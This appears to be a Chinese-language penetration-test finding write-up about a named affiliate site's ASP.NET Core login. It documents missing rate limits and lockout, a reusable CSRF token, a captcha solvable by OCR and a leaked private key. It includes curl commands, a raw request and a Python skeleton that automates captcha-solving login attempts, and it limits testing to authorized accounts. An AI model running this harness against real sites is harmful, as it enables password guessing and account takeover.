# ASP.NET Core 联盟/会员站登录面：无频控 + 无锁定 + token 复用 + 4 位码可 OCR

实例：https://affiliate.12bangkok.com（ASP.NET Core + Byte-nginx）
来源：task#241 / finding_id=3366（verified / confirmed / medium）

## 1. 适用面 / 前置

- 目标登录页 POST `/Auth/SignIn`，表单三件套：`__RequestVerificationToken` + `LoginInfo`（RSA 加密的 `u=&p=&t=`）+ `ValidationKey`（图形码）。
- 登录页把 RSA key 放在 hidden `PublicKey`（本例该字段内联的是完整私钥，另见 kb#28828）。
- 依赖：`python3 + requests + ddddocr + cryptography`。
- **出口选择**：目标按地域分流（直连会被 301 到完全另一个站点），必须用与被测页面一致的出口（本轮走平台录制代理），否则永远打不到 `/Auth/SignIn`。

## 2. 取料（同一会话，缺一步就误判）

```bash
H='https://<affiliate-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 页面 + 隐藏字段（token / PublicKey）
curl -sk -A "$UA" -c cj.txt "$H/en/Home" -o home.html
grep -oE 'name="__RequestVerificationToken"[^>]*value="[^"]+"' home.html
grep -oE 'id="PublicKey"[^>]*value="[^"]+"' home.html

# ② 图形码（每次都要重取，一次性）
curl -sk -A "$UA" -b cj.txt -c cj.txt "$H/Auth/CaptchaImage?_v=$(date +%s%3N)" -o cap.png
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))"
```

`PublicKey` 的 base64 解码后是 PEM；取其中**公钥部分**用 PKCS#1 v1.5 加密即可（前端 JSEncrypt 也是这么用的）。

## 3. 报文与签名

```
LoginInfo = base64( RSA_PKCS1v15_encrypt( "u=<user>&p=<pass>&t=<13位毫秒戳>", 页面公钥 ) )
```

```http
POST /Auth/SignIn HTTP/1.1
Host: <affiliate-host>
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest

__RequestVerificationToken=<上一步 token>&LoginInfo=<base64>&ValidationKey=<4位OCR结果>
```

## 4. 判据（按顺序做，缺一步结论就会错）

| # | 请求 | 期望回显 | 说明 |
|---|---|---|---|
| 0 | 不带 token 提交 | 400 / 0B | token 是**必需**的，别把 400 当成接口不可用 |
| 1 | 正签 + 新验证码，不存在用户 | `200 / 91B` `{"ShouldVerifyAccount":false,"IsOk":false,"Code":0,"Message":"Wrong username or password."}` | ★进了口令校验分支（本条的立足点） |
| 2 | 同一 token 连发 3 次，每次只换新验证码与新 LoginInfo | 三次全 `200/91B` 同文案 | token **非一次性**，CSRF 防护不构成阻力 |
| 3 | ValidationKey 用已用过的旧码 | `200 / 71B` `"You placed an invalid captcha code."` | 验证码一次性，但每次都能 OCR |
| 4 | 连续 10~15 次失败（每次新码） | 无 429、无账号锁定提示、验证码不加长/不升级 | ★防护机制缺失的核心证据 |

补充量化：单请求 0.6~14s（多数 <2s）；`Set-Cookie` 中会话 cookie（本例 `Fanex.AffUserFormSession`）在整个过程中始终为初始值。

## 5. 结论边界（必须写清）

- 成立的是「**在线口令强度验证通道无阻力**」（无频控 / 无锁定 / 验证码可自动识别 / token 可复用），**不是**「已拿到弱口令」。
- 反证条件：若出现 `IsOk=true`、下发新会话 cookie、或 302 到登录后页面 → 升级为凭据命中；本轮均未出现。
- 定级 medium：可无限次在线验证 + 无任何自动化对抗；若目标同时存在账号枚举，风险叠加。

## 6. 失败时的常见原因

- **一直拿到 301 到别的域名**：打错站了（地域分流），换与登录页一致的出口。
- **一直 `Wrong username or password.` 但怀疑报文有问题**：先用"不存在用户"做基线，再用"删 token → 400"与"旧验证码 → invalid captcha"两条对照确认自己确实走在口令分支。
- **`invalid captcha code` 反复出现**：没每次重新取图，或识别值带空格/大小写错。
- **LoginInfo 解不开**：必须用页面当次下发的那把 key 的公钥；自己另造密钥对会落不到口令分支。
- **ddddocr 不稳定**：把图片放大 4 倍再识别，与本例原图结果交叉比对后再提交。

## 7. 复现脚本骨架

```python
import base64, time, requests, ddddocr
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding

s = requests.Session()
s.trust_env = False                      # 或显式走指定代理，按目标地域
UA = {'User-Agent': 'Mozilla/5.0 ... Chrome/131.0.0.0 Safari/537.36'}
html = s.get(f'{H}/en/Home', headers=UA, verify=False).text
token = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', html).group(1)
pem_b64 = re.search(r'id="PublicKey"[^>]*value="([^"]+)"', html).group(1)
pem = base64.b64decode(pem_b64)
pub = serialization.load_pem_private_key(pem, password=None).public_key()   # 私钥也能导出公钥；只给公钥时用 load_pem_public_key

def one(user, pwd):
    png = s.get(f'{H}/Auth/CaptchaImage?_v={int(time.time()*1000)}', headers=UA, verify=False).content
    code = ddddocr.DdddOcr(show_ad=False).classification(png)
    qs = f'u={quote(user)}&p={quote(pwd)}&t={int(time.time()*1000)}'
    info = base64.b64encode(pub.encrypt(qs.encode(), padding.PKCS1v15())).decode()
    r = s.post(f'{H}/Auth/SignIn', headers={**UA, 'X-Requested-With': 'XMLHttpRequest'},
               data={'__RequestVerificationToken': token, 'LoginInfo': info, 'ValidationKey': code},
               verify=False)
    return r.status_code, len(r.content), r.text
```

## 8. 红线

只对自有/授权测试账号与占位口令做次数验证；不做字典爆破（本例仅做"机制是否存在"的 ≤15 次失败计数观察）。